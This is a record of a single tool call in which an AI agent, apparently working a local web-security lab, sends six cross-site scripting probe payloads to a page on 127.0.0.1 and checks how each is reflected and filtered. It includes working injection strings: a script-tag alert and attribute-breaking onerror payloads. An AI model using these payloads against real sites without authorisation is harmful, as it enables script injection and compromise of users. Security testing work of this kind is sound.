# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量对照 6 个探测 payload 的反射原文，判断尖括号/引号/关键字过滤与上下文","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"img src","max-body-size":2048,"max-requests":8,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:33076/page","variables":{"p":["xsstest123","\u003cb\u003exsstest123\u003c/b\u003e","\"\u003e\u003cxsstest123\u003e","\" onerror=alert('XSS') x=\"","x\" onerror=alert('XSS') x=\"","\u003cscript\u003ealert('XSS')\u003c/script\u003e"]}},"identifier":"xss_payload_probe"}
```

